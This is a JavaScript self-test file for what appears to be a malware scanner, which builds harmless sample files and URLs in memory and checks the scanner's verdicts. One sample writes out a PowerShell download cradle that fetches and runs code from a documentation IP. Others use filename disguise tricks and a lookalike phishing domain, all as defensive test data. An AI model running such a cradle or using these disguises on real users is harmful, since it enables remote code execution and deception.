// src/selftest.js — built-in detection test suite ("Lab").
// Every sample is created in memory from harmless bytes: nothing here is functional malware.
// The EICAR string is assembled from fragments so antivirus does not flag this source file.
import { analyzeBuffer, analyzeUrl } from "./analyzer.js";
import { crc32 } from "./engine/utils.js";

const enc = new TextEncoder();
const cat = (...arrs) => { const n = arrs.reduce((a, x) => a + x.length, 0); const o = new Uint8Array(n); let p = 0; for (const a of arrs) { o.set(a, p); p += a.length; } return o; };

function pngChunk(type, data) {
  const t = enc.encode(type);
  const body = cat(t, data);
  const out = new Uint8Array(12 + data.length);
  const dv = new DataView(out.buffer);
  dv.setUint32(0, data.length);
  out.set(body, 4);
  dv.setUint32(8 + data.length, crc32(body));
  return out;
}
function makePng() {
  const ihdr = new Uint8Array(13); const dv = new DataView(ihdr.buffer);
  dv.setUint32(0, 1); dv.setUint32(4, 1); ihdr[8] = 8; ihdr[9] = 2;
  return cat(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), pngChunk("IHDR", ihdr), pngChunk("IDAT", new Uint8Array([8, 0x1d, 1, 3, 0, 252, 255, 0, 0, 0, 255, 0, 1, 0, 0, 0])), pngChunk("IEND", new Uint8Array(0)));
}
function makeZip(entries) {
  const parts = [], central = []; let offset = 0;
  for (const e of entries) {
    const name = enc.encode(e.name), crc = crc32(e.data), len = e.data.length;
    const lh = new Uint8Array(30 + name.length), l = new DataView(lh.buffer);
    l.setUint32(0, 0x04034b50, true); l.setUint16(4, 20, true); l.setUint32(14, crc, true); l.setUint32(18, len, true); l.setUint32(22, len, true); l.setUint16(26, name.length, true); lh.set(name, 30);
    const ch = new Uint8Array(46 + name.length), c = new DataView(ch.buffer);
    c.setUint32(0, 0x02014b50, true); c.setUint16(4, 20, true); c.setUint16(6, 20, true); c.setUint32(16, crc, true); c.setUint32(20, len, true); c.setUint32(24, len, true); c.setUint16(28, name.length, true); c.setUint32(42, offset, true); ch.set(name, 46);
    parts.push(lh, e.data); central.push(ch); offset += lh.length + len;
  }
  const cd = cat(...central), eocd = new Uint8Array(22), d = new DataView(eocd.buffer);
  d.setUint32(0, 0x06054b50, true); d.setUint16(8, entries.length, true); d.setUint16(10, entries.length, true); d.setUint32(12, cd.length, true); d.setUint32(16, offset, true);
  return cat(...parts, cd, eocd);
}
function fakePE(size = 4096) {
  const b = new Uint8Array(size); b[0] = 0x4d; b[1] = 0x5a; b[0x3c] = 0x80;
  b.set(enc.encode("This program cannot be run in DOS mode."), 0x4e);
  return b;
}
function randomBytes(n) { const o = new Uint8Array(n); for (let i = 0; i < n; i += 65536) crypto.getRandomValues(o.subarray(i, Math.min(n, i + 65536))); return o; }

export function buildSamples() {
  const eicar = ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE", "!$H+H*"].join("");
  const png = makePng();
  return [
    { name: "Plain text note", filename: "notes.txt", bytes: enc.encode("Lecture notes: entropy, hashing and magic bytes.\n"), expect: "SAFE", what: "Ordinary text should stay clean." },
    { name: "Valid PNG image", filename: "photo.png", bytes: png, expect: "SAFE", what: "A correct image with nothing appended." },
    { name: "Archive with a text file", filename: "docs.zip", bytes: makeZip([{ name: "readme.txt", data: enc.encode("hello") }]), expect: "SAFE", what: "A harmless ZIP." },
    { name: "EICAR test file", filename: "eicar.com.txt", bytes: enc.encode(eicar), expect: "MALICIOUS", what: "The industry-standard AV test string." },
    { name: "Double extension + fake EXE", filename: "invoice.pdf.exe", bytes: fakePE(), expect: "MALICIOUS", what: "Executable pretending to be a PDF." },
    { name: "EXE disguised as JPEG", filename: "holiday.jpg", bytes: fakePE(), expect: "MALICIOUS", what: "Magic bytes say executable, name says image." },
    { name: "Hidden RTLO filename", filename: "report\u202Efdp.exe", bytes: fakePE(), expect: "MALICIOUS", what: "Right-to-left override hides the real extension." },
    { name: "Image with hidden data", filename: "wallpaper.png", bytes: cat(png, randomBytes(300)), expect: "SUSPICIOUS", what: "Bytes appended after the PNG end marker (possible steganography)." },
    { name: "Image hiding an archive", filename: "meme.png", bytes: cat(png, enc.encode("PK\x03\x04"), randomBytes(300)), expect: "MALICIOUS", what: "A ZIP is smuggled after the image (polyglot dropper)." },
    { name: "Archive hiding an EXE", filename: "photos.zip", bytes: makeZip([{ name: "IMG_0001.jpg.exe", data: fakePE(600) }]), expect: "SUSPICIOUS", what: "ZIP whose only file is a double-extension executable." },
    { name: "PowerShell download cradle", filename: "update.ps1", bytes: enc.encode("powershell -nop -w hidden -enc AAAAAAAAAAAAAAAAAAAAAAAA\nIEX (New-Object Net.WebClient).DownloadString('http://203.0.113.10/a')"), expect: "MALICIOUS", what: "Typical encoded loader pattern (non-functional, documentation IP)." },
    { name: "High-entropy blob", filename: "data.bin", bytes: randomBytes(65536), expect: "SUSPICIOUS", what: "Random bytes with no recognised format." }
  ];
}

export const URL_SAMPLES = [
  { url: "https://github.com/torvalds/linux", expect: "SAFE" },
  { url: "http://192.168.10.5:8080/setup.exe", expect: "MALICIOUS" },
  { url: "https://paypa1-secure-login.xyz/verify/account", expect: "SUSPICIOUS" }
];

export async function runSelfTest(settings = {}) {
  const results = [];
  for (const s of buildSamples()) {
    const r = await analyzeBuffer({ filename: s.filename, bytes: s.bytes, settings, source: "selftest" });
    results.push({ kind: "file", name: s.name, what: s.what, expect: s.expect, got: r.verdict, score: r.riskScore, pass: r.verdict === s.expect, report: r });
  }
  for (const s of URL_SAMPLES) {
    const r = analyzeUrl(s.url, settings);
    results.push({ kind: "url", name: s.url, what: "URL heuristics", expect: s.expect, got: r.verdict, score: r.riskScore, pass: r.verdict === s.expect, report: r });
  }
  return results;
}
